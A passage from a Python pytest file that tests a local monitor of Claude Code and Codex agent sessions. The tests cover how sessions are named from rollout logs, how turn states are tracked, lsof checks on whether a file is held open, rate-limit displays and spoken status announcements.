    assert [window_tone(u) for u in (69, 70, 89, 90)] == ["normal", "ahead", "ahead", "over"]


def test_each_new_prompt_restarts_the_working_clock_without_a_word():
    async def scenario():
        rig = Rig()
        hooks = ClaudeHooks(rig.watcher, None)
        base = {"session_id": "s1", "cwd": "/Users/me/code/app"}
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit"})
        rig.now += 240
        await hooks.handle({**base, "hook_event_name": "PostToolUse", "tool_name": "Bash"})
        assert rig.states[-1]["sessions"][0]["since"] == 1000.0  # same turn: the clock keeps running
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit"})
        assert rig.states[-1]["sessions"][0]["since"] == 1240.0 and rig.said == []

    run(scenario)


def _rollout(path, *entries):
    with open(path, "a") as f:
        for kind, payload in entries:
            entry = {"type": kind if kind != "x" else "event_msg", "payload": payload}
            entry["timestamp"] = "2026-12-01T19:00:00Z"
            f.write(json.dumps(entry) + "\n")


@pytest.mark.parametrize(
    ("has_prompt", "event_prompt", "thread_name", "expected"),
    [
        pytest.param(True, "", "", "Check the sample data", id="response-item"),
        pytest.param(True, "Run the fixture tests", "", "Run the fixture tests", id="user-message-event"),
        pytest.param(True, "Run the fixture tests", "Fixture cleanup", "Fixture cleanup", id="thread-name"),
        pytest.param(False, "", "", "sample-project", id="folder-name"),
    ],
)
def test_codex_rollout_name_precedence(tmp_path, has_prompt, event_prompt, thread_name, expected):
    from watch_sources import CodexSessions

    async def scenario():
        rig = Rig()
        folder = tmp_path / "2026" / "12" / "01"
        folder.mkdir(parents=True)
        path = folder / "rollout-exec.jsonl"
        _rollout(path, ("session_meta", {"id": "exec-thread", "cwd": "/tmp/sample-project",
                                         "originator": "Codex Desktop", "source": "vscode"}))
        for wrapper in (
            '  <environment_context shell="zsh">Synthetic context</environment_context>',
            "<user_instructions>Synthetic instructions</user_instructions>",
            "<INSTRUCTIONS>Synthetic instructions</INSTRUCTIONS>",
            "<user_action>Synthetic action</user_action>",
            "<turn_aborted>Synthetic interruption</turn_aborted>",
            "<heartbeat>Synthetic heartbeat</heartbeat>",
            "<external_codex_apps_context>Synthetic app context</external_codex_apps_context>",
            "# AGENTS.md instructions for /tmp/sample-project\nSynthetic instructions",
        ):
            _rollout(path, ("response_item", {"type": "message", "role": "user",
                                              "content": [{"type": "input_text", "text": wrapper}]}))
        _rollout(path, ("response_item", {"type": "message", "role": "assistant",
                                          "content": [{"type": "output_text", "text": "Synthetic reply"}]}))
        if has_prompt:
            _rollout(path, ("response_item", {"type": "message", "role": "user", "content": [
                {"type": "input_text", "text": " Check the"},
                {"type": "input_image", "text": "unused image metadata"},
                {"type": "input_text", "text": "\nsample data  "},
            ]}), ("response_item", {"type": "message", "role": "user",
                                    "content": [{"type": "input_text", "text": "A later prompt"}]}))
        if event_prompt:
            _rollout(path, ("x", {"type": "user_message", "message": event_prompt}))
        index = tmp_path / "session_index.jsonl"
        if thread_name:
            index.write_text(json.dumps({"id": "exec-thread", "thread_name": thread_name}) + "\n")
        codex = CodexSessions(rig.watcher, tmp_path, index, clock=lambda: rig.now)
        await codex.poll()
        assert rig.watcher.names("codex") == {"exec-thread": expected}

    run(scenario)


@pytest.mark.parametrize(("parts", "expected"), [
    (["<execution_constraints>Work as a single agent.</execution_constraints>\nReview the sample diff"],
     "Review the sample diff"),
    (['<image name=[Image #1]>', None, '</image> Check the screenshot'], "Check the screenshot"),
    (["<context>A synthetic repo.</context>\n<task>Audit the fixtures</task>"], "Audit the fixtures"),
    (["<task>Summarize the sample report</task>"], "Summarize the sample report"),
])
def test_codex_rollout_names_tagged_and_image_led_prompts(tmp_path, parts, expected):
    from watch_sources import CodexSessions

    async def scenario():
        rig = Rig()
        folder = tmp_path / "2026" / "12" / "01"
        folder.mkdir(parents=True)
        content = [{"type": "input_image"} if part is None else {"type": "input_text", "text": part} for part in parts]
        _rollout(folder / "rollout-exec.jsonl", ("session_meta", {"id": "tagged", "cwd": "/tmp/project"}),
                 ("response_item", {"type": "message", "role": "user", "content": content}),
                 ("x", {"type": "task_started"}))
        codex = CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now)
        await codex.poll()
        assert rig.watcher.names("codex") == {"tagged": expected}

    run(scenario)


def test_codex_rollout_late_user_message_renames_the_session_without_restarting_it(tmp_path):
    from watch_sources import CodexSessions

    async def scenario():
        rig = Rig()
        folder = tmp_path / "2026" / "12" / "01"
        folder.mkdir(parents=True)
        path = folder / "rollout-exec.jsonl"
        _rollout(path, ("session_meta", {"id": "exec-thread", "cwd": "/tmp/sample-project"}),
                 ("x", {"type": "task_started"}),
                 ("response_item", {"type": "message", "role": "user", "content": [
                     {"type": "input_text", "text": "Check the sample data"},
                 ]}))
        codex = CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now)
        await codex.poll()
        first, = rig.watcher.snapshot()["sessions"]
        assert first["name"] == "Check the sample data"
        rig.now += 60
        _rollout(path, ("x", {"type": "user_message", "message": "Run the fixture tests"}))
        await codex.poll()
        renamed, = rig.watcher.snapshot()["sessions"]
        assert (renamed["name"], renamed["state"], renamed["since"]) == ("Run the fixture tests", "working", first["since"])
        assert rig.said == []

    run(scenario)


def test_codex_sessions_show_working_then_finished_from_codex_files_and_notify_does_not_repeat_it(tmp_path):
    import time as _time
    from watch_sources import CodexNotify, CodexSessions

    async def scenario():
        rig = Rig()
        day = _time.localtime(rig.now)
        folder = tmp_path / "sessions" / f"{day.tm_year:04d}" / f"{day.tm_mon:02d}" / f"{day.tm_mday:02d}"
        folder.mkdir(parents=True)
        path = folder / "rollout-x.jsonl"
        codex = CodexSessions(rig.watcher, tmp_path / "sessions", None, clock=lambda: rig.now)
        notify = CodexNotify(rig.watcher, None, sessions=codex)
        _rollout(path, ("session_meta", {"id": "t1", "cwd": "/Users/me/code/api"}),
                 ("x", {"type": "user_message", "message": "fix the flaky test"}), ("x", {"type": "task_started"}))
        await codex.poll()
        assert rig.watcher.state_of("codex", "t1") == "working" and rig.said == []  # first sight: no word
        assert rig.states[-1]["sessions"][0]["name"] == "fix the flaky test"
        rig.now += 60
        limits = {"primary": {"used_percent": 40.0, "window_minutes": 300, "resets_at": rig.now + 3600}}
        _rollout(path, ("x", {"type": "token_count", "rate_limits": limits}),
                 ("x", {"type": "task_complete", "last_agent_message": "Fixed it."}))
        await notify.handle({"type": "agent-turn-complete", "thread-id": "t1", "cwd": "/Users/me/code/api"})
        assert rig.watcher.state_of("codex", "t1") == "finished"
        assert rig.said == [("Codex finished fix the flaky test.", False)]  # once, not twice
        assert codex.limits()["primary"]["used_percent"] == 40.0
        _rollout(path, ("x", {"type": "task_started"}))
        await codex.poll()
        assert rig.watcher.state_of("codex", "t1") == "working" and rig.states[-1]["sessions"][0]["since"] == rig.now
        _rollout(path, ("x", {"type": "task_complete", "last_agent_message": "Should I also update the docs?"}))
        await codex.poll()
        assert rig.watcher.state_of("codex", "t1") == "waiting" and rig.said[-1][1] is True

    run(scenario)


def test_codex_finds_a_resumed_app_rollout_in_an_old_folder_and_expires_it(tmp_path):
    from watch_sources import TAIL_BYTES, TITLE_CHARS, CodexSessions

    async def scenario():
        rig = Rig()
        rig.now = time.time()
        folder = tmp_path / "sessions" / "2024" / "01" / "01"
        folder.mkdir(parents=True)
        path = folder / "rollout-app.jsonl"
        prompt = "Review the synthetic test results and summarize the changes in the sample project."
        _rollout(path, ("session_meta", {"id": "app-thread", "cwd": "/tmp/project", "originator": "Codex Desktop"}),
                 ("response_item", {"type": "message", "role": "user",
                                    "content": [{"type": "input_text", "text": prompt}]}))
        with path.open("a") as f:
            f.write(json.dumps({"type": "large_record", "synthetic": "x" * (2 * TAIL_BYTES)}) + "\n")
        _rollout(path, ("x", {"type": "turn_started"}))
        codex = CodexSessions(rig.watcher, tmp_path / "sessions", None, clock=lambda: rig.now)
        await codex.poll()
        row, = rig.watcher.snapshot()["sessions"]
        assert (row["id"], row["repo"], row["state"]) == ("codex:app-thread", "project", "working")
        assert row["name"] == prompt[:TITLE_CHARS - 3].rstrip() + "..."
        assert not rig.said
        _rollout(path, ("x", {"type": "turn_aborted"}))
        await codex.poll()
        assert rig.watcher.state_of("codex", "app-thread") == "finished"
        rig.now += codex.ACTIVE_SECONDS + 1
        await codex.poll()
        assert not rig.watcher.snapshot()["sessions"]

    run(scenario)


@pytest.mark.parametrize("state", ["working", "waiting"])
def test_codex_quiet_working_and_waiting_rows_outlive_the_rollout_scan_window(tmp_path, state):
    from watch_sources import CodexSessions

    async def scenario():
        rig = Rig(stale_ttl=7200)
        folder = tmp_path / "2026" / "12" / "01"
        folder.mkdir(parents=True)
        path = folder / "rollout-quiet.jsonl"
        _rollout(path, ("session_meta", {"id": "quiet", "cwd": "/tmp/project"}), ("x", {"type": "task_started"}))
        if state == "waiting":
            _rollout(path, ("x", {"type": "task_complete", "last_agent_message": "Should I run the tests?"}))
        os.utime(path, (rig.now, rig.now))
        codex = CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now, held=lambda paths: dict.fromkeys(paths, True))
        await codex.poll()
        row = rig.watcher.session("codex", "quiet")
        since = row.since
        assert row.state == state
        rig.now += codex.ACTIVE_SECONDS + 1
        await rig.watcher.tick()
        await codex.poll()
        assert rig.watcher.session("codex", "quiet") is row
        assert (row.state, row.since) == (state, since)
        if state == "waiting":
            assert rig.watcher.kept_waiting() == codex.ACTIVE_SECONDS + 1
        rig.now += 7200 - codex.ACTIVE_SECONDS
        await rig.watcher.tick()
        assert rig.watcher.state_of("codex", "quiet") is None

    run(scenario)


SID = "00000000-0000-7000-8000-000000000003"


def _at(path, when):
    os.utime(path, (when, when))  # the file's clock follows the rig's


def _quiet_codex_turn(tmp_path, rig, answers, on_look=None):
    """A Codex turn that started and wrote nothing since, read by a CodexSessions whose lsof answers in turn."""
    from watch_sources import CodexSessions

    folder = tmp_path / "2000" / "01" / "02"
    folder.mkdir(parents=True)
    path = folder / f"rollout-2000-01-02T12-00-00-{SID}.jsonl"
    _rollout(path, ("session_meta", {"id": SID, "cwd": "/tmp/plan-review"}),
             ("x", {"type": "task_started", "turn_id": "turn-1"}))
    _at(path, rig.now)
    asked = []

    def held(paths):
        asked.append(list(paths))
        if on_look:
            on_look(path)
        return dict.fromkeys(paths, answers[min(len(asked), len(answers)) - 1])

    return path, asked, CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now, held=held)


def test_a_codex_turn_whose_codex_is_gone_ends_quietly_and_stays_over(tmp_path):
    async def scenario():
        rig = Rig()
        path, asked, codex = _quiet_codex_turn(tmp_path, rig, [True, False])
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "working"
        rig.now += codex.GONE_QUIET_SECONDS - 1
        await codex.poll()
        assert asked == []  # a turn quiet for under two minutes is not looked at
        rig.now += 1
        await codex.poll()
        assert asked == [[path]] and rig.watcher.state_of("codex", SID) == "working"  # its Codex still writes it
        rig.now += codex.GONE_CHECK_SECONDS - 1
        await codex.poll()
        assert len(asked) == 1  # at most one look a minute
        rig.now += 1
        await codex.poll()
        row = rig.watcher.session("codex", SID)
        assert len(asked) == 2 and (row.state, row.detail) == ("finished", "Interrupted")
        assert rig.said == []  # old news: no word, no beep
        _rollout(path, ("x", {"type": "thread_settings_applied"}))  # the Codex app opening the thread later
        _at(path, rig.now)
        rig.now += 5
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "finished"
        # Past the scan window and forgotten by the Watcher, then written again: still the same dead turn.
        rig.now += codex.ACTIVE_SECONDS + 1
        await rig.watcher.tick()
        await codex.poll()
        assert rig.watcher.session("codex", SID) is None
        _rollout(path, ("x", {"type": "thread_settings_applied"}))
        _at(path, rig.now)
        await codex.poll()
        row = rig.watcher.session("codex", SID)
        assert (row.state, row.detail) == ("finished", "Interrupted") and rig.said == []
        _rollout(path, ("x", {"type": "task_started", "turn_id": "turn-2"}))  # a new turn is work again
        rig.now += 5
        _at(path, rig.now)
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "working"

    run(scenario)


def test_a_turn_ended_by_a_look_comes_back_when_its_codex_writes_again(tmp_path):
    async def scenario():
        rig = Rig()
        path, _asked, codex = _quiet_codex_turn(tmp_path, rig, [False])
        await codex.poll()
        rig.now += codex.GONE_QUIET_SECONDS
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "finished"
        _rollout(path, ("x", {"type": "token_count", "info": {"total_token_usage": {}}}))  # the model answered
        _at(path, rig.now)
        rig.now += 5
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "working"
        _rollout(path, ("x", {"type": "task_complete", "turn_id": "turn-1", "last_agent_message": "Done."}))
        _at(path, rig.now)
        rig.now += 5
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "finished" and rig.watcher.session("codex", SID).detail == ""

    run(scenario)


@pytest.mark.parametrize("ending", ["disk", "notify"])
def test_a_turn_ended_by_a_look_that_then_ends_for_real_is_not_reopened(tmp_path, ending):
    from watch_sources import CodexNotify

    async def scenario():
        rig = Rig()
        path, _asked, codex = _quiet_codex_turn(tmp_path, rig, [False])
        await codex.poll()
        rig.now += codex.GONE_QUIET_SECONDS
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "finished"
        if ending == "disk":
            _rollout(path, ("x", {"type": "task_complete", "turn_id": "turn-1", "last_agent_message": "Done."}))
        else:
            await CodexNotify(rig.watcher, None, sessions=codex).handle(
                {"type": "agent-turn-complete", "thread-id": SID, "turn-id": "turn-1", "cwd": "/tmp/plan-review"})
        _rollout(path, ("x", {"type": "token_count", "info": {"total_token_usage": {}}}))
        _at(path, rig.now)
        rig.now += 5
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "finished"

    run(scenario)


def test_a_rate_limit_update_does_not_reopen_a_turn_ended_by_a_look(tmp_path):
    async def scenario():
        rig = Rig()
        path, _asked, codex = _quiet_codex_turn(tmp_path, rig, [False])
        await codex.poll()
        rig.now += codex.GONE_QUIET_SECONDS
        await codex.poll()
        _rollout(path, ("x", {"type": "token_count", "info": None, "rate_limits": {"primary": {"used_percent": 1}}}))
        _at(path, rig.now)
        rig.now += 5
        await codex.poll()
        assert rig.watcher.state_of("codex", SID) == "finished"

    run(scenario)


def test_held_open_does_not_answer_when_lsof_could_not_look_everywhere(tmp_path, monkeypatch):
    import watch_sources

    fake = tmp_path / "lsof"
    fake.write_text("#!/bin/sh\necho 'lsof: PID list read error' >&2\nexit 1\n")
    fake.chmod(0o755)
    monkeypatch.setattr(watch_sources.shutil, "which", lambda _name: str(fake))
    rollout = tmp_path / "rollout.jsonl"
    rollout.write_text("")
    assert watch_sources.held_open([rollout]) == {rollout: None}


def test_a_write_while_lsof_runs_keeps_the_turn_working(tmp_path):
    async def scenario():
        rig = Rig()
        _path, _asked, codex = _quiet_codex_turn(
            tmp_path, rig, [False], on_look=lambda path: _rollout(path, ("x", {"type": "token_count", "info": {}})))
        await codex.poll()
        rig.now += codex.GONE_QUIET_SECONDS
        await codex.poll()
        assert len(_asked) == 1 and rig.watcher.state_of("codex", SID) == "working"  # it wrote during the look

    run(scenario)


@pytest.mark.parametrize("answer", [True, None])
def test_a_quiet_codex_turn_stays_working_while_written_or_when_lsof_cannot_tell(tmp_path, answer):
    async def scenario():
        rig = Rig()
        _path, asked, codex = _quiet_codex_turn(tmp_path, rig, [answer])
        await codex.poll()
        for _ in range(3):
            rig.now += codex.GONE_QUIET_SECONDS
            await codex.poll()
        assert len(asked) == 3 and rig.watcher.state_of("codex", SID) == "working"

    run(scenario)


def test_a_working_codex_row_past_the_scan_window_is_still_looked_at(tmp_path):
    async def scenario():
        rig = Rig(stale_ttl=7200)
        _path, asked, codex = _quiet_codex_turn(tmp_path, rig, [True, False])
        await codex.poll()
        rig.now += codex.ACTIVE_SECONDS + 1
        await codex.poll()
        assert len(asked) == 1 and rig.watcher.state_of("codex", SID) == "working"  # a long think, still written
        rig.now += codex.GONE_CHECK_SECONDS
        await codex.poll()
        row = rig.watcher.session("codex", SID)
        assert len(asked) == 2 and (row.state, row.detail) == ("finished", "Interrupted")  # its Codex died later
        rig.now += 5
        await rig.watcher.tick()
        await codex.poll()
        assert rig.watcher.session("codex", SID) is row  # it stays up its ten minutes like any finished row
        rig.now += codex.GONE_KEEP_SECONDS
        await rig.watcher.tick()
        await codex.poll()
        assert rig.watcher.session("codex", SID) is None and not codex._files  # the file is let go too

    run(scenario)


def test_held_open_counts_only_another_process_writing_the_file(tmp_path):
    import shutil
    import subprocess
    import sys

    from watch_sources import held_open

    if not (shutil.which("lsof") or os.path.exists("/usr/sbin/lsof")):
        pytest.skip("no lsof here")
    written, read = tmp_path / "written.jsonl", tmp_path / "read.jsonl"
    written.write_text("")
    read.write_text("")
    child = subprocess.Popen([sys.executable, "-c", "import sys, time; w = open(sys.argv[1], 'a'); "
                              "r = open(sys.argv[2]); print('open', flush=True); time.sleep(60)", str(written), str(read)],
                             stdout=subprocess.PIPE, text=True)
    try:
        assert child.stdout.readline().strip() == "open"
        assert held_open([written, read]) == {written: True, read: False}  # a reader (tail -f) does not count
    finally:
        child.kill()
        child.wait()
    assert held_open([written]) == {written: False}
    with written.open("a"):
        assert held_open([written]) == {written: False}  # this process's own handle never counts
    missing = tmp_path / "missing.jsonl"
    assert held_open([missing, read]) == {missing: None, read: False}
    assert held_open([]) == {}


@pytest.mark.parametrize(("messages", "expected"), [
    (["<recommended_plugins>\nHere is a list of plugins that are available but not installed.\n</recommended_plugins>",
      "<execution_constraints>Work as a single agent.</execution_constraints>\n\n# Review request: the sample plan"],
     "Review request: the sample plan"),
    (["<request>Fix the failing tests</request>"], "Fix the failing tests"),
    (["## Tidy the sample fixtures"], "Tidy the sample fixtures"),
])
def test_codex_rollout_names_skip_the_plugins_notice_and_a_heading_mark(tmp_path, messages, expected):
    from watch_sources import CodexSessions

    async def scenario():
        rig = Rig()
        folder = tmp_path / "2026" / "12" / "09"
        folder.mkdir(parents=True)
        _rollout(folder / "rollout-exec.jsonl", ("session_meta", {"id": "plan", "cwd": "/tmp/plan-review"}),
                 *(("response_item", {"type": "message", "role": "user", "content": [{"type": "input_text", "text": text}]})
                   for text in messages),
                 ("x", {"type": "task_started"}))
        await CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now).poll()
        assert rig.watcher.names("codex") == {"plan": expected}

    run(scenario)


def test_codex_user_message_names_drop_a_heading_mark(tmp_path):
    from watch_sources import CodexSessions

    async def scenario():
        rig = Rig()
        folder = tmp_path / "2026" / "12" / "09"
        folder.mkdir(parents=True)
        _rollout(folder / "rollout-tui.jsonl", ("session_meta", {"id": "tui", "cwd": "/tmp/plan-review"}),
                 ("x", {"type": "user_message", "message": "# Review request: the sample plan"}),
                 ("x", {"type": "task_started"}))
        await CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now).poll()
        assert rig.watcher.names("codex") == {"tui": "Review request: the sample plan"}

    run(scenario)


def test_codex_spawn_and_guardian_rollouts_leave_the_parent_working_and_review_stays_visible(tmp_path):
    from watch_sources import CodexNotify, CodexSessions

    async def scenario():
        rig = Rig()
        folder = tmp_path / "2026" / "12" / "01"
        folder.mkdir(parents=True)
        codex = CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now)
        notify = CodexNotify(rig.watcher, None, sessions=codex)
        parent, child = "11111111-1111-1111-1111-111111111111", "22222222-2222-2222-2222-222222222222"
        parent_meta = {"id": parent, "cwd": "/tmp/project"}
        parent_path, child_path = (folder / f"rollout-{sid}.jsonl" for sid in (parent, child))
        _rollout(parent_path, ("session_meta", parent_meta), ("x", {"type": "task_started", "turn_id": "p1"}))
        await codex.poll()
        since = rig.watcher.session("codex", parent).since
        rig.now += 150
        child_path.touch()  # The filename can appear before the first complete metadata record.
        await codex.poll()
        assert rig.watcher.state_of("codex", child) is None
        _rollout(child_path, ("session_meta", {"id": child, "cwd": "/tmp/helper", "source": {
            "subagent": {"thread_spawn": {"parent_thread_id": parent}}}}), ("session_meta", parent_meta),
            ("x", {"type": "task_started", "turn_id": "p1"}), ("x", {"type": "turn_aborted", "turn_id": "p1"}),
            ("x", {"type": "task_started", "turn_id": "c1"}))
        guardian_path = folder / "rollout-guardian.jsonl"
        _rollout(guardian_path, ("session_meta", {"id": "guardian", "source": {"subagent": {"other": "guardian"}}}),
                 ("x", {"type": "task_started"}))
        _rollout(folder / "rollout-review.jsonl", ("session_meta", {"id": "review", "cwd": "/tmp/review",
                 "source": {"subagent": "review"}}), ("x", {"type": "task_started"}))
        await codex.poll()
        rig.now += 90
        for path, sid in ((child_path, child), (guardian_path, "guardian")):
            _rollout(path, ("x", {"type": "task_complete", "turn_id": "c1", "last_agent_message": "Done."}))
            await notify.handle({"type": "agent-turn-complete", "thread-id": sid, "turn-id": "c1"})
        assert rig.watcher.names("codex") == {parent: "project", "review": "review"}
        row = rig.watcher.session("codex", parent)
        assert (row.state, row.since) == ("working", since) and not rig.said
        _rollout(parent_path, ("x", {"type": "task_complete", "turn_id": "p1"}))
        await codex.poll()
        assert rig.said == [("Codex finished project.", False)]

    run(scenario)


def test_a_headless_codex_exec_run_never_shows_on_the_beaver(tmp_path):
    """`codex exec` (another agent's lane, a script) is not a chat you answer: no row, no announcement."""
    from watch_sources import CodexNotify, CodexSessions

    async def scenario():
        rig = Rig()
        folder = tmp_path / "2026" / "12" / "15"
        folder.mkdir(parents=True)
        codex = CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now)
        notify = CodexNotify(rig.watcher, None, sessions=codex)
        lane, app = "33333333-3333-3333-3333-333333333333", "44444444-4444-4444-4444-444444444444"
        _rollout(folder / f"rollout-{lane}.jsonl", ("session_meta", {"id": lane, "cwd": "/tmp/lane", "source": "exec",
                 "originator": "codex_exec"}), ("x", {"type": "task_started", "turn_id": "t1"}))
        _rollout(folder / f"rollout-{app}.jsonl", ("session_meta", {"id": app, "cwd": "/tmp/app", "source": "vscode",
                 "originator": "Codex Desktop"}), ("x", {"type": "task_started", "turn_id": "a1"}))
        await codex.poll()
        rig.now += 60
        _rollout(folder / f"rollout-{lane}.jsonl", ("x", {"type": "task_complete", "turn_id": "t1", "last_agent_message": "Done."}))
        await notify.handle({"type": "agent-turn-complete", "thread-id": lane, "turn-id": "t1"})
        assert rig.watcher.names("codex") == {app: "app"} and not rig.said

    run(scenario)


def test_codex_notify_fills_a_late_rollout_completion_only_once(tmp_path):
    from watch_sources import CodexNotify, CodexSessions

    async def scenario():
        rig = Rig()
        rig.now = time.time()
        folder = tmp_path / "2024" / "01" / "01"
        folder.mkdir(parents=True)
        path = folder / "rollout-app.jsonl"
        _rollout(path, ("session_meta", {"id": "late", "cwd": "/tmp/project"}),
                 ("x", {"type": "task_started", "turn_id": "one"}))
        codex = CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now)
        notify = CodexNotify(rig.watcher, None, sessions=codex)
        await codex.poll()
        await notify.handle({"type": "agent-turn-complete", "thread-id": "late", "turn-id": "one", "cwd": "/tmp/project"})
        assert rig.watcher.state_of("codex", "late") == "finished"
        _rollout(path, ("x", {"type": "task_complete", "turn_id": "one"}))
        await codex.poll()
        assert rig.said == [("Codex finished project.", False)]

    run(scenario)


def test_claude_sessions_survive_a_restart_unless_they_would_have_expired():
    async def scenario():
        rig = Rig()
        await rig.watcher.update("claude", "a", name="app", state="working")
        await rig.watcher.update("claude", "b", name="old", state="finished")
        await rig.watcher.update("devin", "d", name="sso", state="waiting")
        saved = json.loads(json.dumps(rig.watcher.export()))
        assert {s["key"] for s in saved} == {"claude:a", "claude:b"}  # Devin is read again from its API
        later = Rig()
        later.now = rig.now + 700  # past the 10 minutes a finished session stays
        later.watcher.restore(saved)
        assert later.watcher.state_of("claude", "a") == "working" and later.watcher.state_of("claude", "b") is None
        later.watcher.restore([{"bogus": 1}, "nope"])  # a damaged file is skipped, not fatal

    run(scenario)


def test_codex_limits_are_read_like_the_monitor_by_window_length_and_two_agents_get_short_labels():
    from codex_limits import parse_limits
    from device_link import device_board
    from usage import codex_usage
    now = 2_000_000.0
    result = {"rateLimitsByLimitId": {"codex": {
        "primary": {"usedPercent": 12, "windowDurationMins": 300, "resetsAt": now + 3600},
        "secondary": {"usedPercent": 47, "windowDurationMins": 10080, "resetsAt": now + 3 * 86400}}}}
    windows = parse_limits(result)
    assert [w["label"] for w in windows] == ["5h", "wk"]
    weekly_only = parse_limits({"rateLimits": {"limitId": "codex", "primary": {
        "usedPercent": 47, "windowDurationMins": 10080, "resetsAt": now + 3 * 86400}}})
    assert [w["label"] for w in weekly_only] == ["wk"]  # no five-hour window reported: none shown
    assert parse_limits({"rateLimits": {"limitId": "other", "primary": {"usedPercent": 1, "windowDurationMins": 300}}}) is None
    view = codex_usage(windows, now)
    assert view == {"items": [{"label": "5h", "pct": 12, "tone": "normal"}, {"label": "wk", "pct": 47, "tone": "good"}],
                    "stale": False}
    claude = {"window": "five hour", "used": 37, "week": 56, "fable": 79, "stale": False, "resets_in": "",
              "tones": {"used": "normal", "week": "good", "fable": "good"}}
    board = device_board({"caption": "", "sessions": [], "now": now, "usage": claude, "codex_usage": view})
    assert [g["logo"] for g in board["usage"]] == ["claude", "codex"]
    assert [i["label"] for g in board["usage"] for i in g["items"]] == ["5h", "wk", "F", "5h", "wk"]  # "wk" stays (Dec 4)


def test_codex_limits_view_hides_old_readings_and_windows_that_reset():
    from codex_limits import CodexLimits
    clock = {"now": 1000.0}
    limits = CodexLimits(None, clock=lambda: clock["now"])
    limits._reading = (1000.0, [{"label": "5h", "used": 50.0, "resets_at": 1100.0},
                                {"label": "wk", "used": 20.0, "resets_at": 9000.0}])
    assert [w["label"] for w in limits.view()] == ["5h", "wk"]
    clock["now"] = 1101.0
    assert [w["label"] for w in limits.view()] == ["wk"]  # the five-hour window reset: not carried across it
    clock["now"] = 1000.0 + 121
    assert limits.view() is None  # older than two minutes, like the monitor


def test_a_codex_turn_that_finished_long_ago_does_not_come_back_after_a_restart(tmp_path):
    import time as _time
    from watch_sources import CodexSessions

    async def scenario():
        rig = Rig()
        rig.now = 1_796_000_000.0
        day = _time.localtime(rig.now)
        folder = tmp_path / f"{day.tm_year:04d}" / f"{day.tm_mon:02d}" / f"{day.tm_mday:02d}"
        folder.mkdir(parents=True)
        old = _time.strftime("%Y-%m-%dT%H:%M:%SZ", _time.gmtime(rig.now - 30 * 60))
        (folder / "rollout-old.jsonl").write_text("\n".join(json.dumps(e) for e in (
            {"timestamp": old, "type": "session_meta", "payload": {"id": "t-old", "cwd": "/x/approval-test"}},
            {"timestamp": old, "type": "event_msg", "payload": {"type": "task_started"}},
            {"timestamp": old, "type": "event_msg", "payload": {"type": "task_complete", "last_agent_message": "Hi."}},
        )) + "\n")
        codex = CodexSessions(rig.watcher, tmp_path, None, clock=lambda: rig.now)
        codex.ACTIVE_SECONDS = 10 ** 12  # the file's mtime is today; this test is about the turn's own time
        await codex.poll()
        assert rig.said == [] and rig.states[-1]["sessions"][0]["since"] == rig.now - 30 * 60
        await rig.watcher.tick()
        assert rig.watcher.state_of("codex", "t-old") is None  # finished half an hour ago: gone, as before the restart

    run(scenario)


def test_focus_mode_and_smart_silence_keep_finished_quiet_but_always_say_what_needs_you(tmp_path):
    idle = {"seconds": 300.0}
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60,
                           smart_silence=True, idle_seconds=lambda: idle["seconds"])
    watcher, commands = app.state.watcher, app.state.commands
    clock = {"now": 1000.0}
    watcher._clock = lambda: clock["now"]
    said: list[str] = []

    async def scenario():
        async def record(text, alert):
            said.append(text)
        watcher._on_say = record
        await watcher.update("claude", "a", name="app", state="working")
        clock["now"] += 20
        await watcher.update("claude", "a", name="app", state="finished")
        assert said == [] and watcher.snapshot()["card"]["status"] == "finished"  # short turn: card only
        await watcher.update("claude", "a", name="app", state="working")
        clock["now"] += 300
        idle["seconds"] = 5
        await watcher.update("claude", "a", name="app", state="finished")
        assert said == ["Claude Code finished app."]  # long turn: said, at the Mac too (Dec 5)
        said.clear()
        await watcher.update("claude", "a", name="app", state="working")
        clock["now"] += 300
        idle["seconds"] = 300
        await watcher.update("claude", "a", name="app", state="finished")
        assert said == ["Claude Code finished app."]  # and away
        assert commands.is_command("focus on") and commands.is_command("focus off")
        await commands.handle("focus on")
        assert watcher.focus and watcher.snapshot()["focus"] is True and said[-1].startswith("Focus on")
        await watcher.update("claude", "a", name="app", state="working")
        clock["now"] += 300
        await watcher.update("claude", "a", name="app", state="finished")
        assert said[-1].startswith("Focus on")  # focus: finished is not spoken
        await watcher.update("claude", "a", name="app", state="waiting", detail="Permission to use Bash")
        assert said[-1].startswith("Claude Code needs you on app.")  # what needs you always is
        await commands.handle("focus off")
        assert not watcher.focus and said[-1].startswith("Focus off")

    run(scenario)


def test_transcripts_that_echo_the_prompt_or_come_back_in_another_script_are_dropped():
    from stt import PROMPT, clean_transcript
    assert clean_transcript("Busy Beaver, a voice assistant that orders food on DoorDash. Short commands: cancel, stop, yes, repeat.",
                            "Busy Beaver, a voice assistant that orders food on DoorDash. Short commands: cancel, stop, yes, repeat.") == ""
    assert clean_transcript("Claude Code, Codex, Devin. Yes. No. Repeat.", PROMPT) == ""  # the hint echoed back
    assert clean_transcript("Конек") == ""                     # another script for an English command
    assert clean_transcript("Yes.") == "Yes."                    # a real one-word answer is kept
    assert clean_transcript("focus on") == "focus on"
    assert clean_transcript("Use the second option, the one with Slack threads") == "Use the second option, the one with Slack threads"
    assert clean_transcript("Конек", language="") == "Конек"   # with language detection on, it is left alone


def test_agent_time_counts_busy_wall_clock_and_parallel_agents_and_says_each_full_hour_once(monkeypatch):
    monkeypatch.setattr("watch.SPEAK_MILESTONES", True)  # the hourly lines are off in v1
    from watch import duration, milestone_line

    async def scenario():
        rig = Rig()
